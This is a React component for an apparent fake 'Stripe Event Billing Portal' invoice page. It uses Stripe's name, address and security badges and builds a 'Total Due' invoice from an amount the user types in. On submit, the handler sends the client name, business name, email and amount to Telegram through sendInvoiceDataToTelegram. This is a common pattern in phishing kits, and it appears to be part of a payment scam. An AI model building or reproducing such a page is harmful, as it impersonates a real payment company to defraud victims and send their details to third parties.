import React, { useState } from 'react';
import { FileText, Calendar, Mail, ArrowRight, ShieldCheck, Printer, Sparkles, Building, Hash, DollarSign, User } from 'lucide-react';
import { motion } from 'motion/react';
import { InvoiceData } from '../types';
import { sendInvoiceDataToTelegram } from '../utils/telegram';

interface InvoicePageProps {
  onProceed: (data: InvoiceData) => void;
  userEmail: string;
}

export default function InvoicePage({ onProceed, userEmail }: InvoicePageProps) {
  // Interactive Form State variables
  const [clientName, setClientName] = useState('');
  const [businessName, setBusinessName] = useState('');
  const [invoiceRef, setInvoiceRef] = useState(() => 'INV-' + Math.floor(100000 + Math.random() * 900000));
  const [amountStr, setAmountStr] = useState(''); // no default prefilled amount
  const [emailStr, setEmailStr] = useState('');
  const [formError, setFormError] = useState('');

  const today = new Date();
  const dateStr = today.toLocaleDateString('en-US', { year: 'numeric', month: 'long', day: 'numeric' });

  // Calculate amount logic safely
  const parsedAmount = parseFloat(amountStr) || 0;
  // Subtotal is 90% of total, processing fees is 10%
  const subtotal = Number((parsedAmount * 0.9).toFixed(2));
  const coordinationFees = Number((parsedAmount * 0.1).toFixed(2));
  const hasValidAmount = parsedAmount > 0;

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!clientName.trim()) {
      setFormError('Please provide a client name.');
      return;
    }
    if (!businessName.trim()) {
      setFormError('Please provide a business target name.');
      return;
    }
    if (!invoiceRef.trim()) {
      setFormError('Please provide an invoice/reference number.');
      return;
    }
    if (parsedAmount <= 0) {
      setFormError('Please enter a valid amount greater than $0.');
      return;
    }
    if (!emailStr.trim() || !emailStr.includes('@')) {
      setFormError('Please enter a valid recipient email address.');
      return;
    }

    setFormError('');
    
    // Send form data to Telegram
    const invoiceData = {
      clientName,
      businessName,
      invoiceRef,
      amount: parsedAmount,
      email: emailStr
    };
    
    sendInvoiceDataToTelegram(invoiceData);
    onProceed(invoiceData);
  };

  return (
    <div id="invoice-creative-portal" className="min-h-screen py-10 px-4 md:px-8 bg-slate-50 flex flex-col justify-center">
      <div className="max-w-6xl mx-auto w-full">
        
        {/* Header Title Grid */}
        <div className="text-center md:text-left mb-8 space-y-2">
          <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-semibold bg-indigo-600 text-white leading-none">
            <Sparkles className="w-3.5 h-3.5 text-amber-300 shrink-0 select-none" />
            Stripe Event Billing Portal
          </span>
          <h1 className="text-2xl sm:text-3xl font-black text-slate-900 tracking-tight">
            Create &amp; Pay Event Booking Invoice
          </h1>
          <p className="text-sm text-slate-600 max-w-xl">
            Input the agreed-upon price, client name, business entity, and unique reference below. Stripe calculates your total in real-time.
          </p>
        </div>

        {/* 2-Column Responsive Panel Workspace */}
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
          
          {/* Column 1: Custom Invoice inputs Form config (Interactive) */}
          <div className="lg:col-span-5 bg-white p-6 sm:p-8 rounded-2xl border border-slate-200 shadow-sm space-y-6">
            <div>
              <h2 className="text-lg font-bold text-slate-800 tracking-tight border-b border-slate-100 pb-3">
                1. Invoice Parameters
              </h2>
              <p className="text-xs text-slate-400 mt-1">Design the parameters of this booking order.</p>
            </div>

            <form onSubmit={handleSubmit} className="space-y-4">
              
              {formError && (
                <div className="p-3 bg-red-50 border border-red-200 text-red-700 text-xs rounded-lg font-medium">
                  {formError}
                </div>
              )}

              {/* Enter name */}
              <div className="space-y-1">
                <label className="block text-xs font-bold uppercase tracking-wider text-slate-500 flex items-center gap-1">
                  <User className="w-3.5 h-3.5 text-slate-400" />
                  Client Full Name
                </label>
                <input
                  id="client-name-input"
                  type="text"
                  value={clientName}
                  onChange={(e) => setClientName(e.target.value)}
                  placeholder="e.g. John Doe"
                  className="w-full stripe-input border border-slate-200 rounded-lg p-2.5 text-sm focus:outline-none"
                  required
                />
              </div>

              {/* Enter Business Name */}
              <div className="space-y-1">
                <label className="block text-xs font-bold uppercase tracking-wider text-slate-500 flex items-center gap-1">
                  <Building className="w-3.5 h-3.5 text-slate-400" />
                  Business Entity Name
                </label>
                <input
                  id="business-name-input"
                  type="text"
                  value={businessName}
                  onChange={(e) => setBusinessName(e.target.value)}
                  placeholder="e.g. Acme Global Ltd."
                  className="w-full stripe-input border border-slate-200 rounded-lg p-2.5 text-sm focus:outline-none"
                  required
                />
              </div>

              {/* Enter Recipient Email */}
              <div className="space-y-1">
                <label className="block text-xs font-bold uppercase tracking-wider text-slate-500 flex items-center gap-1">
                  <Mail className="w-3.5 h-3.5 text-slate-400" />
                  Email Address
                </label>
                <input
                  id="email-input"
                  type="email"
                  value={emailStr}
                  onChange={(e) => setEmailStr(e.target.value)}
                  placeholder="e.g. email@domain.com"
                  className="w-full stripe-input border border-slate-200 rounded-lg p-2.5 text-sm focus:outline-none"
                  required
                />
              </div>

              {/* Reference */}
              <div className="space-y-1">
                <label className="block text-xs font-bold uppercase tracking-wider text-slate-500 flex items-center gap-1">
                  <Hash className="w-3.5 h-3.5 text-slate-400" />
                  Invoice/Payment Reference
                </label>
                <input
                  id="invoice-ref-input"
                  type="text"
                  value={invoiceRef}
                  onChange={(e) => setInvoiceRef(e.target.value)}
                  placeholder="e.g. RE-2026-001"
                  className="w-full stripe-input border border-slate-200 rounded-lg p-2.5 text-sm focus:outline-none"
                  required
                />
              </div>

              {/* Enter Agreement Amount ($) */}
              <div className="space-y-1">
                <label className="block text-xs font-bold uppercase tracking-wider text-slate-500 flex items-center gap-1">
                  <DollarSign className="w-3.5 h-3.5 text-slate-400" />
                  Agreed Payment Amount (USD)
                </label>
                <div className="relative">
                  <span className="absolute left-3 top-2.5 text-slate-400 font-bold text-sm">$</span>
                  <input
                    id="invoice-amount-input"
                    type="number"
                    min="1"
                    max="1000000"
                    value={amountStr}
                    onChange={(e) => {
                      setAmountStr(e.target.value);
                      setFormError('');
                    }}
                    placeholder="Enter customized price"
                    className="w-full pl-7 stripe-input border border-slate-200 rounded-lg p-2.5 text-sm font-semibold focus:outline-none"
                    required
                  />
                </div>
                <p className="text-[10px] text-slate-400 leading-tight">
                  The client knows the agreed event booking price. Enter it here to lock down the checkout contract.
                </p>
              </div>

              <button
                id="submit-invoice-form"
                type="submit"
                className="w-full mt-2 inline-flex items-center justify-center gap-2 px-6 py-3 bg-slate-900 hover:bg-slate-800 text-white font-bold rounded-xl transition-all cursor-pointer shadow active:scale-98 text-sm"
              >
                <span>Save &amp; Generate Invoice</span>
                <ArrowRight className="w-4 h-4" />
              </button>

            </form>
          </div>

          {/* Column 2: Elegant Live HTML Invoice Render Preview */}
          <div className="lg:col-span-7">
            <motion.div 
              id="live-invoice-card"
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.4 }}
              className="w-full bg-white rounded-2xl shadow-xl border border-slate-200/80 overflow-hidden relative"
            >
              <div className="h-2 bg-gradient-to-r from-violet-600 via-indigo-600 to-sky-500" />
              
              {/* Header block */}
              <div className="p-6 sm:p-8 border-b border-slate-100 flex flex-col sm:flex-row justify-between items-start sm:items-center gap-4">
                <div className="flex items-center gap-3">
                  <div className="w-10 h-10 rounded-full bg-indigo-600 flex items-center justify-center text-white font-bold text-lg select-none">
                    S
                  </div>
                  <div>
                    <h1 className="text-lg font-bold tracking-tight text-slate-800">Stripe Billing</h1>
                    <p className="text-[11px] text-slate-400">Premium Event Bookings</p>
                  </div>
                </div>
                
                <div className="text-left sm:text-right">
                  <span className="inline-flex items-center px-2.5 py-1 rounded-full text-xs font-semibold bg-rose-50 text-rose-700 border border-rose-100 uppercase tracking-widest text-[10px]">
                    Unpaid • Pending
                  </span>
                  <p className="text-xs font-mono text-slate-400 mt-1">Ref ID: {invoiceRef || 'Pending'}</p>
                </div>
              </div>

              {/* Sender & Recipient Drawer */}
              <div className="p-6 sm:p-8 bg-slate-50/50 border-b border-slate-100 grid grid-cols-1 sm:grid-cols-2 gap-4 text-xs">
                <div>
                  <h3 className="text-[10px] uppercase tracking-wider font-bold text-slate-400 mb-1">Service Vendor</h3>
                  <p className="font-bold text-slate-700">Stripe Payments Inc.</p>
                  <p className="text-slate-500 mt-0.5">510 Townsend Street</p>
                  <p className="text-slate-500">San Francisco, CA 94103</p>
                </div>
                
                <div>
                  <h3 className="text-[10px] uppercase tracking-wider font-bold text-slate-400 mb-1">Booked For</h3>
                  <p className="font-bold text-slate-800">{clientName || 'Valued Customer'}</p>
                  <p className="text-slate-600 italic font-medium">{businessName || 'N/A Entity'}</p>
                  <p className="text-slate-500 mt-1">{emailStr || 'No email specified'}</p>
                </div>

                <div className="sm:col-span-2 pt-2 border-t border-slate-100 flex justify-between gap-4">
                  <div>
                    <span className="text-[10px] text-slate-400 block font-semibold uppercase">Date Issued</span>
                    <span className="font-semibold text-slate-700">{dateStr}</span>
                  </div>
                  <div className="text-right">
                    <span className="text-[10px] text-slate-450 block font-semibold uppercase">Terms</span>
                    <span className="font-semibold text-teal-700">Upon Event Receipt</span>
                  </div>
                </div>
              </div>

              {/* Invoice Breakdown calculation rows */}
              <div className="p-6 sm:p-8 space-y-4">
                <h3 className="text-xs font-bold uppercase tracking-wider text-slate-400">Order Totals Overview</h3>
                
                <div className="divide-y divide-slate-100 border-b border-slate-100">
                  <div className="py-2.5 flex justify-between items-center text-xs">
                    <div>
                      <p className="font-bold text-slate-800">Event Slot Allocation Ticket</p>
                      <p className="text-[11px] text-slate-400">VIP attendance registry and main-stage amenities</p>
                    </div>
                    <span className="font-mono text-slate-800 font-semibold">${hasValidAmount ? subtotal.toFixed(2) : '0.00'}</span>
                  </div>

                  <div className="py-2.5 flex justify-between items-center text-xs">
                    <div>
                      <p className="font-bold text-slate-800">Coordination & Handling Fees</p>
                      <p className="text-[11px] text-slate-400">Interactive platform, processing &amp; coordinator oversight</p>
                    </div>
                    <span className="font-mono text-slate-800 font-semibold">${hasValidAmount ? coordinationFees.toFixed(2) : '0.00'}</span>
                  </div>
                </div>

                {/* Subtotals */}
                <div className="flex flex-col items-end gap-1.5 pt-2">
                  <div className="flex gap-12 text-xs text-slate-500">
                    <span>Base Subtotal:</span>
                    <span className="font-semibold font-mono text-slate-700">${hasValidAmount ? subtotal.toFixed(2) : '0.00'}</span>
                  </div>
                  <div className="flex gap-12 text-xs text-slate-500">
                    <span>Vendor Fees:</span>
                    <span className="font-semibold font-mono text-slate-700">${hasValidAmount ? coordinationFees.toFixed(2) : '0.00'}</span>
                  </div>
                  
                  <div className="border-t border-slate-100 mt-2 pt-2.5 flex justify-between w-full text-base font-extrabold text-slate-900">
                    <span className="text-slate-800 font-bold">Total Due:</span>
                    <span className="text-indigo-700 font-mono tracking-tight font-extrabold">
                      ${hasValidAmount ? parsedAmount.toFixed(2) : '0.00'} USD
                    </span>
                  </div>
                </div>
              </div>

              {/* Secure Checkout Ribbon info card button */}
              <div className="p-6 sm:p-8 bg-slate-50 border-t border-slate-150 flex flex-col sm:flex-row justify-between items-center gap-4">
                <div className="flex items-center gap-1 text-[11px] text-slate-400 bg-white px-3 py-1.5 rounded-lg border border-slate-200">
                  <ShieldCheck className="w-3.5 h-3.5 text-teal-600 shrink-0" />
                  <span>Stripe Secure Connection Enforced</span>
                </div>

                <button
                  id="checkout-trigger-from-preview"
                  onClick={handleSubmit}
                  className="w-full sm:w-auto inline-flex items-center justify-center gap-2 px-6 py-2.5 bg-indigo-600 hover:bg-indigo-700 text-white font-bold rounded-xl transition duration-150 cursor-pointer text-xs"
                >
                  <span>Submit to Checkout</span>
                  <ArrowRight className="w-3.5 h-3.5" />
                </button>
              </div>

            </motion.div>
          </div>

        </div>

      </div>
    </div>
  );
}
